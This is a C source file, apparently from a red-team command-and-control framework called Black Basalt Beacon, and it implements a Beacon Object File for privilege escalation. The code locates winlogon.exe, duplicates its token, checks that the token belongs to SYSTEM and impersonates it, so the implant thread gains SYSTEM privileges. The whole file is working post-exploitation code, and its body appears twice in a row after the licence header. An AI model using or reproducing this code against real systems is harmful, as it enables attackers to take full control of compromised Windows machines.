/*
	This file is part of Black Basalt Beacon.

	Black Basalt Beacon Object file prot is not free software: 
	you can't redistribute it and/or modify
	it under the terms of our private License as published by
	the LazyOwn RedTeam, either version 1 of the License, or
	(at your option) any later version.

	Black Basalt Beacon BOF LazyLoader is distributed in the hope that it will be useful,
	but WITHOUT ANY WARRANTY; without even the implied warranty of
	MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
	License for more details.

	You should have received a copy of the icense
	along with Black Basalt Beacon BOF LazyLoader.  If not, see <https://lazyown.ct.ws/>.

	Copyright (c) LazyOwn RedTeam 2025. All rights reserved.
*/
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include "beacon.h"

// Símbolos garantizados en g_symbol_table
extern PVOID __imp_LoadLibraryA;
extern PVOID __imp_GetProcAddress;
extern PVOID __imp_CloseHandle;
extern PVOID __imp_ImpersonateLoggedOnUser;
extern PVOID __imp_RevertToSelf;

#define TH32CS_SNAPPROCESS 0x00000002

typedef struct tagPROCESSENTRY32 {
    DWORD dwSize;
    DWORD cntUsage;
    DWORD th32ProcessID;
    ULONG_PTR th32DefaultHeapID;
    DWORD th32ModuleID;
    DWORD cntThreads;
    DWORD th32ParentProcessID;
    LONG pcPriClassBase;
    DWORD dwFlags;
    CHAR szExeFile[MAX_PATH];
} PROCESSENTRY32, *LPPROCESSENTRY32;

static int my_stricmp(const char* s1, const char* s2) {
    char c1, c2;
    while (*s1 && *s2) {
        c1 = (*s1 >= 'A' && *s1 <= 'Z') ? (*s1 + 32) : *s1;
        c2 = (*s2 >= 'A' && *s2 <= 'Z') ? (*s2 + 32) : *s2;
        if (c1 != c2) break;
        s1++; s2++;
    }
    c1 = (*s1 >= 'A' && *s1 <= 'Z') ? (*s1 + 32) : *s1;
    c2 = (*s2 >= 'A' && *s2 <= 'Z') ? (*s2 + 32) : *s2;
    return (int)c1 - (int)c2;
}

void go(char *args, int alen) {
    BeaconPrintf(CALLBACK_OUTPUT, "[SUDO][*] Iniciando escalada a SYSTEM mediante impersonación...\n");

    // Resolución de símbolos garantizados
    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;
    BOOL (WINAPI *pCloseHandle)(HANDLE) = (BOOL(WINAPI*)(HANDLE))__imp_CloseHandle;
    BOOL (WINAPI *pImpersonateLoggedOnUser)(HANDLE) = (BOOL(WINAPI*)(HANDLE))__imp_ImpersonateLoggedOnUser;

    if (!pLoadLibraryA || !pGetProcAddress || !pCloseHandle || !pImpersonateLoggedOnUser) {
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] APIs críticas no disponibles\n");
        return;
    }

    HMODULE hAdvapi32 = pLoadLibraryA("advapi32.dll");
    if (!hAdvapi32) {
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] No se pudo cargar advapi32.dll\n");
        return;
    }

    // Resolver APIs necesarias desde advapi32.dll
    typedef BOOL (WINAPI *pOpenProcessToken_t)(HANDLE, DWORD, PHANDLE);
    typedef BOOL (WINAPI *pDuplicateTokenEx_t)(HANDLE, DWORD, LPSECURITY_ATTRIBUTES, SECURITY_IMPERSONATION_LEVEL, TOKEN_TYPE, PHANDLE);
    typedef BOOL (WINAPI *pGetTokenInformation_t)(HANDLE, TOKEN_INFORMATION_CLASS, LPVOID, DWORD, PDWORD);
    typedef PUCHAR (WINAPI *pGetSidSubAuthorityCount_t)(PSID);
    typedef DWORD* (WINAPI *pGetSidSubAuthority_t)(PSID, DWORD);

    pOpenProcessToken_t pOpenProcessToken = (pOpenProcessToken_t)pGetProcAddress(hAdvapi32, "OpenProcessToken");
    pDuplicateTokenEx_t pDuplicateTokenEx = (pDuplicateTokenEx_t)pGetProcAddress(hAdvapi32, "DuplicateTokenEx");
    pGetTokenInformation_t pGetTokenInformation = (pGetTokenInformation_t)pGetProcAddress(hAdvapi32, "GetTokenInformation");
    pGetSidSubAuthorityCount_t pGetSidSubAuthorityCount = (pGetSidSubAuthorityCount_t)pGetProcAddress(hAdvapi32, "GetSidSubAuthorityCount");
    pGetSidSubAuthority_t pGetSidSubAuthority = (pGetSidSubAuthority_t)pGetProcAddress(hAdvapi32, "GetSidSubAuthority");

    if (!pOpenProcessToken || !pDuplicateTokenEx || !pGetTokenInformation || !pGetSidSubAuthorityCount || !pGetSidSubAuthority) {
        pCloseHandle((HANDLE)hAdvapi32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] Falta una o más APIs de advapi32.dll\n");
        return;
    }

    HMODULE hKernel32 = pLoadLibraryA("kernel32.dll");
    if (!hKernel32) {
        pCloseHandle((HANDLE)hAdvapi32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] No se pudo cargar kernel32.dll\n");
        return;
    }

    typedef HANDLE (WINAPI *pCreateToolhelp32Snapshot_t)(DWORD, DWORD);
    typedef BOOL (WINAPI *pProcess32First_t)(HANDLE, LPPROCESSENTRY32);
    typedef BOOL (WINAPI *pProcess32Next_t)(HANDLE, LPPROCESSENTRY32);
    typedef HANDLE (WINAPI *pOpenProcess_t)(DWORD, BOOL, DWORD);
    typedef LPVOID (WINAPI *pVirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);
    typedef BOOL (WINAPI *pVirtualFree_t)(LPVOID, SIZE_T, DWORD);

    pCreateToolhelp32Snapshot_t pCreateToolhelp32Snapshot = (pCreateToolhelp32Snapshot_t)pGetProcAddress(hKernel32, "CreateToolhelp32Snapshot");
    pProcess32First_t pProcess32First = (pProcess32First_t)pGetProcAddress(hKernel32, "Process32First");
    pProcess32Next_t pProcess32Next = (pProcess32Next_t)pGetProcAddress(hKernel32, "Process32Next");
    pOpenProcess_t pOpenProcess = (pOpenProcess_t)pGetProcAddress(hKernel32, "OpenProcess");
    pVirtualAlloc_t pVirtualAlloc = (pVirtualAlloc_t)pGetProcAddress(hKernel32, "VirtualAlloc");
    pVirtualFree_t pVirtualFree = (pVirtualFree_t)pGetProcAddress(hKernel32, "VirtualFree");

    if (!pCreateToolhelp32Snapshot || !pProcess32First || !pProcess32Next || !pOpenProcess || !pVirtualAlloc || !pVirtualFree) {
        pCloseHandle((HANDLE)hAdvapi32);
        pCloseHandle((HANDLE)hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] Falta una o más APIs de kernel32.dll\n");
        return;
    }

    // Buscar winlogon.exe
    DWORD winlogon_pid = 0;
    HANDLE hSnap = pCreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) {
        pCloseHandle((HANDLE)hAdvapi32);
        pCloseHandle((HANDLE)hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] CreateToolhelp32Snapshot falló\n");
        return;
    }

    PROCESSENTRY32 pe32 = {0};
    pe32.dwSize = sizeof(PROCESSENTRY32);
    if (pProcess32First(hSnap, &pe32)) {
        do {
            if (pe32.th32ProcessID <= 4) continue;
            if (my_stricmp(pe32.szExeFile, "winlogon.exe") == 0) {
                winlogon_pid = pe32.th32ProcessID;
                break;
            }
        } while (pProcess32Next(hSnap, &pe32));
    }
    pCloseHandle(hSnap);

    if (winlogon_pid == 0) {
        pCloseHandle((HANDLE)hAdvapi32);
        pCloseHandle((HANDLE)hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] No se encontró winlogon.exe\n");
        return;
    }

    // Abrir winlogon.exe para obtener token
    HANDLE hProcess = pOpenProcess(PROCESS_QUERY_INFORMATION, FALSE, winlogon_pid);
    if (!hProcess) {
        pCloseHandle((HANDLE)hAdvapi32);
        pCloseHandle((HANDLE)hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] OpenProcess falló\n");
        return;
    }

    HANDLE hToken = NULL;
    if (!pOpenProcessToken(hProcess, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY, &hToken)) {
        pCloseHandle(hProcess);
        pCloseHandle((HANDLE)hAdvapi32);
        pCloseHandle((HANDLE)hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] OpenProcessToken falló\n");
        return;
    }
    pCloseHandle(hProcess);

    HANDLE hPrimaryToken = NULL;
    if (!pDuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &hPrimaryToken)) {
        pCloseHandle(hToken);
        pCloseHandle((HANDLE)hAdvapi32);
        pCloseHandle((HANDLE)hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] DuplicateTokenEx falló\n");
        return;
    }
    pCloseHandle(hToken);

    // Validar que el token es de SYSTEM (RID = 18)
    DWORD dwSize = 0;
    pGetTokenInformation(hPrimaryToken, TokenUser, NULL, 0, &dwSize);
    if (dwSize == 0) {
        pCloseHandle(hPrimaryToken);
        pCloseHandle((HANDLE)hAdvapi32);
        pCloseHandle((HANDLE)hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] GetTokenInformation tamaño 0\n");
        return;
    }

    void* pBuf = pVirtualAlloc(NULL, dwSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!pBuf) {
        pCloseHandle(hPrimaryToken);
        pCloseHandle((HANDLE)hAdvapi32);
        pCloseHandle((HANDLE)hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] VirtualAlloc para token falló\n");
        return;
    }

    if (!pGetTokenInformation(hPrimaryToken, TokenUser, pBuf, dwSize, &dwSize)) {
        pVirtualFree(pBuf, 0, MEM_RELEASE);
        pCloseHandle(hPrimaryToken);
        pCloseHandle((HANDLE)hAdvapi32);
        pCloseHandle((HANDLE)hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] GetTokenInformation falló\n");
        return;
    }

    TOKEN_USER* pTokenUser = (TOKEN_USER*)pBuf;
    PSID pSid = pTokenUser->User.Sid;
    PUCHAR pCount = pGetSidSubAuthorityCount(pSid);
    if (!pCount || *pCount < 1) {
        pVirtualFree(pBuf, 0, MEM_RELEASE);
        pCloseHandle(hPrimaryToken);
        pCloseHandle((HANDLE)hAdvapi32);
        pCloseHandle((HANDLE)hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] SID inválido\n");
        return;
    }

    DWORD* pRid = pGetSidSubAuthority(pSid, *pCount - 1);
    BOOL isSystem = (pRid && *pRid == 18);
    pVirtualFree(pBuf, 0, MEM_RELEASE);

    if (!isSystem) {
        pCloseHandle(hPrimaryToken);
        pCloseHandle((HANDLE)hAdvapi32);
        pCloseHandle((HANDLE)hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] Token NO es de SYSTEM (RID != 18)\n");
        return;
    }

    // === IMPERSONACIÓN: el núcleo del BOF ===
    if (!pImpersonateLoggedOnUser(hPrimaryToken)) {
        pCloseHandle(hPrimaryToken);
        pCloseHandle((HANDLE)hAdvapi32);
        pCloseHandle((HANDLE)hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] ImpersonateLoggedOnUser falló\n");
        return;
    }

    pCloseHandle((HANDLE)hAdvapi32);
    pCloseHandle((HANDLE)hKernel32);

    BeaconPrintf(CALLBACK_OUTPUT, "[SUDO][+] ¡Impersonación como SYSTEM activa en el hilo actual!\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[SUDO][+] El beacon ahora opera con privilegios de SYSTEM.\n");
}#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include "beacon.h"

// Símbolos garantizados en g_symbol_table
extern PVOID __imp_LoadLibraryA;
extern PVOID __imp_GetProcAddress;
extern PVOID __imp_CloseHandle;
extern PVOID __imp_ImpersonateLoggedOnUser;
extern PVOID __imp_RevertToSelf;

#define TH32CS_SNAPPROCESS 0x00000002

typedef struct tagPROCESSENTRY32 {
    DWORD dwSize;
    DWORD cntUsage;
    DWORD th32ProcessID;
    ULONG_PTR th32DefaultHeapID;
    DWORD th32ModuleID;
    DWORD cntThreads;
    DWORD th32ParentProcessID;
    LONG pcPriClassBase;
    DWORD dwFlags;
    CHAR szExeFile[MAX_PATH];
} PROCESSENTRY32, *LPPROCESSENTRY32;

static int my_stricmp(const char* s1, const char* s2) {
    char c1, c2;
    while (*s1 && *s2) {
        c1 = (*s1 >= 'A' && *s1 <= 'Z') ? (*s1 + 32) : *s1;
        c2 = (*s2 >= 'A' && *s2 <= 'Z') ? (*s2 + 32) : *s2;
        if (c1 != c2) break;
        s1++; s2++;
    }
    c1 = (*s1 >= 'A' && *s1 <= 'Z') ? (*s1 + 32) : *s1;
    c2 = (*s2 >= 'A' && *s2 <= 'Z') ? (*s2 + 32) : *s2;
    return (int)c1 - (int)c2;
}

void go(char *args, int alen) {
    BeaconPrintf(CALLBACK_OUTPUT, "[SUDO][*] Iniciando escalada a SYSTEM mediante impersonación...\n");

    // Resolución de símbolos garantizados
    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;
    BOOL (WINAPI *pCloseHandle)(HANDLE) = (BOOL(WINAPI*)(HANDLE))__imp_CloseHandle;
    BOOL (WINAPI *pImpersonateLoggedOnUser)(HANDLE) = (BOOL(WINAPI*)(HANDLE))__imp_ImpersonateLoggedOnUser;

    if (!pLoadLibraryA || !pGetProcAddress || !pCloseHandle || !pImpersonateLoggedOnUser) {
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] APIs críticas no disponibles\n");
        return;
    }

    HMODULE hAdvapi32 = pLoadLibraryA("advapi32.dll");
    if (!hAdvapi32) {
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] No se pudo cargar advapi32.dll\n");
        return;
    }

    // Resolver APIs necesarias desde advapi32.dll
    typedef BOOL (WINAPI *pOpenProcessToken_t)(HANDLE, DWORD, PHANDLE);
    typedef BOOL (WINAPI *pDuplicateTokenEx_t)(HANDLE, DWORD, LPSECURITY_ATTRIBUTES, SECURITY_IMPERSONATION_LEVEL, TOKEN_TYPE, PHANDLE);
    typedef BOOL (WINAPI *pGetTokenInformation_t)(HANDLE, TOKEN_INFORMATION_CLASS, LPVOID, DWORD, PDWORD);
    typedef PUCHAR (WINAPI *pGetSidSubAuthorityCount_t)(PSID);
    typedef DWORD* (WINAPI *pGetSidSubAuthority_t)(PSID, DWORD);

    pOpenProcessToken_t pOpenProcessToken = (pOpenProcessToken_t)pGetProcAddress(hAdvapi32, "OpenProcessToken");
    pDuplicateTokenEx_t pDuplicateTokenEx = (pDuplicateTokenEx_t)pGetProcAddress(hAdvapi32, "DuplicateTokenEx");
    pGetTokenInformation_t pGetTokenInformation = (pGetTokenInformation_t)pGetProcAddress(hAdvapi32, "GetTokenInformation");
    pGetSidSubAuthorityCount_t pGetSidSubAuthorityCount = (pGetSidSubAuthorityCount_t)pGetProcAddress(hAdvapi32, "GetSidSubAuthorityCount");
    pGetSidSubAuthority_t pGetSidSubAuthority = (pGetSidSubAuthority_t)pGetProcAddress(hAdvapi32, "GetSidSubAuthority");

    if (!pOpenProcessToken || !pDuplicateTokenEx || !pGetTokenInformation || !pGetSidSubAuthorityCount || !pGetSidSubAuthority) {
        pCloseHandle((HANDLE)hAdvapi32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] Falta una o más APIs de advapi32.dll\n");
        return;
    }

    HMODULE hKernel32 = pLoadLibraryA("kernel32.dll");
    if (!hKernel32) {
        pCloseHandle((HANDLE)hAdvapi32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] No se pudo cargar kernel32.dll\n");
        return;
    }

    typedef HANDLE (WINAPI *pCreateToolhelp32Snapshot_t)(DWORD, DWORD);
    typedef BOOL (WINAPI *pProcess32First_t)(HANDLE, LPPROCESSENTRY32);
    typedef BOOL (WINAPI *pProcess32Next_t)(HANDLE, LPPROCESSENTRY32);
    typedef HANDLE (WINAPI *pOpenProcess_t)(DWORD, BOOL, DWORD);
    typedef LPVOID (WINAPI *pVirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);
    typedef BOOL (WINAPI *pVirtualFree_t)(LPVOID, SIZE_T, DWORD);

    pCreateToolhelp32Snapshot_t pCreateToolhelp32Snapshot = (pCreateToolhelp32Snapshot_t)pGetProcAddress(hKernel32, "CreateToolhelp32Snapshot");
    pProcess32First_t pProcess32First = (pProcess32First_t)pGetProcAddress(hKernel32, "Process32First");
    pProcess32Next_t pProcess32Next = (pProcess32Next_t)pGetProcAddress(hKernel32, "Process32Next");
    pOpenProcess_t pOpenProcess = (pOpenProcess_t)pGetProcAddress(hKernel32, "OpenProcess");
    pVirtualAlloc_t pVirtualAlloc = (pVirtualAlloc_t)pGetProcAddress(hKernel32, "VirtualAlloc");
    pVirtualFree_t pVirtualFree = (pVirtualFree_t)pGetProcAddress(hKernel32, "VirtualFree");

    if (!pCreateToolhelp32Snapshot || !pProcess32First || !pProcess32Next || !pOpenProcess || !pVirtualAlloc || !pVirtualFree) {
        pCloseHandle((HANDLE)hAdvapi32);
        pCloseHandle((HANDLE)hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] Falta una o más APIs de kernel32.dll\n");
        return;
    }

    // Buscar winlogon.exe
    DWORD winlogon_pid = 0;
    HANDLE hSnap = pCreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) {
        pCloseHandle((HANDLE)hAdvapi32);
        pCloseHandle((HANDLE)hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] CreateToolhelp32Snapshot falló\n");
        return;
    }

    PROCESSENTRY32 pe32 = {0};
    pe32.dwSize = sizeof(PROCESSENTRY32);
    if (pProcess32First(hSnap, &pe32)) {
        do {
            if (pe32.th32ProcessID <= 4) continue;
            if (my_stricmp(pe32.szExeFile, "winlogon.exe") == 0) {
                winlogon_pid = pe32.th32ProcessID;
                break;
            }
        } while (pProcess32Next(hSnap, &pe32));
    }
    pCloseHandle(hSnap);

    if (winlogon_pid == 0) {
        pCloseHandle((HANDLE)hAdvapi32);
        pCloseHandle((HANDLE)hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] No se encontró winlogon.exe\n");
        return;
    }

    // Abrir winlogon.exe para obtener token
    HANDLE hProcess = pOpenProcess(PROCESS_QUERY_INFORMATION, FALSE, winlogon_pid);
    if (!hProcess) {
        pCloseHandle((HANDLE)hAdvapi32);
        pCloseHandle((HANDLE)hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] OpenProcess falló\n");
        return;
    }

    HANDLE hToken = NULL;
    if (!pOpenProcessToken(hProcess, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY, &hToken)) {
        pCloseHandle(hProcess);
        pCloseHandle((HANDLE)hAdvapi32);
        pCloseHandle((HANDLE)hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] OpenProcessToken falló\n");
        return;
    }
    pCloseHandle(hProcess);

    HANDLE hPrimaryToken = NULL;
    if (!pDuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &hPrimaryToken)) {
        pCloseHandle(hToken);
        pCloseHandle((HANDLE)hAdvapi32);
        pCloseHandle((HANDLE)hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] DuplicateTokenEx falló\n");
        return;
    }
    pCloseHandle(hToken);

    // Validar que el token es de SYSTEM (RID = 18)
    DWORD dwSize = 0;
    pGetTokenInformation(hPrimaryToken, TokenUser, NULL, 0, &dwSize);
    if (dwSize == 0) {
        pCloseHandle(hPrimaryToken);
        pCloseHandle((HANDLE)hAdvapi32);
        pCloseHandle((HANDLE)hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] GetTokenInformation tamaño 0\n");
        return;
    }

    void* pBuf = pVirtualAlloc(NULL, dwSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!pBuf) {
        pCloseHandle(hPrimaryToken);
        pCloseHandle((HANDLE)hAdvapi32);
        pCloseHandle((HANDLE)hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] VirtualAlloc para token falló\n");
        return;
    }

    if (!pGetTokenInformation(hPrimaryToken, TokenUser, pBuf, dwSize, &dwSize)) {
        pVirtualFree(pBuf, 0, MEM_RELEASE);
        pCloseHandle(hPrimaryToken);
        pCloseHandle((HANDLE)hAdvapi32);
        pCloseHandle((HANDLE)hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] GetTokenInformation falló\n");
        return;
    }

    TOKEN_USER* pTokenUser = (TOKEN_USER*)pBuf;
    PSID pSid = pTokenUser->User.Sid;
    PUCHAR pCount = pGetSidSubAuthorityCount(pSid);
    if (!pCount || *pCount < 1) {
        pVirtualFree(pBuf, 0, MEM_RELEASE);
        pCloseHandle(hPrimaryToken);
        pCloseHandle((HANDLE)hAdvapi32);
        pCloseHandle((HANDLE)hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] SID inválido\n");
        return;
    }

    DWORD* pRid = pGetSidSubAuthority(pSid, *pCount - 1);
    BOOL isSystem = (pRid && *pRid == 18);
    pVirtualFree(pBuf, 0, MEM_RELEASE);

    if (!isSystem) {
        pCloseHandle(hPrimaryToken);
        pCloseHandle((HANDLE)hAdvapi32);
        pCloseHandle((HANDLE)hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] Token NO es de SYSTEM (RID != 18)\n");
        return;
    }

    // === IMPERSONACIÓN: el núcleo del BOF ===
    if (!pImpersonateLoggedOnUser(hPrimaryToken)) {
        pCloseHandle(hPrimaryToken);
        pCloseHandle((HANDLE)hAdvapi32);
        pCloseHandle((HANDLE)hKernel32);
        BeaconPrintf(CALLBACK_ERROR, "[SUDO][-] ImpersonateLoggedOnUser falló\n");
        return;
    }

    pCloseHandle((HANDLE)hAdvapi32);
    pCloseHandle((HANDLE)hKernel32);

    BeaconPrintf(CALLBACK_OUTPUT, "[SUDO][+] ¡Impersonación como SYSTEM activa en el hilo actual!\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[SUDO][+] El beacon ahora opera con privilegios de SYSTEM.\n");
}
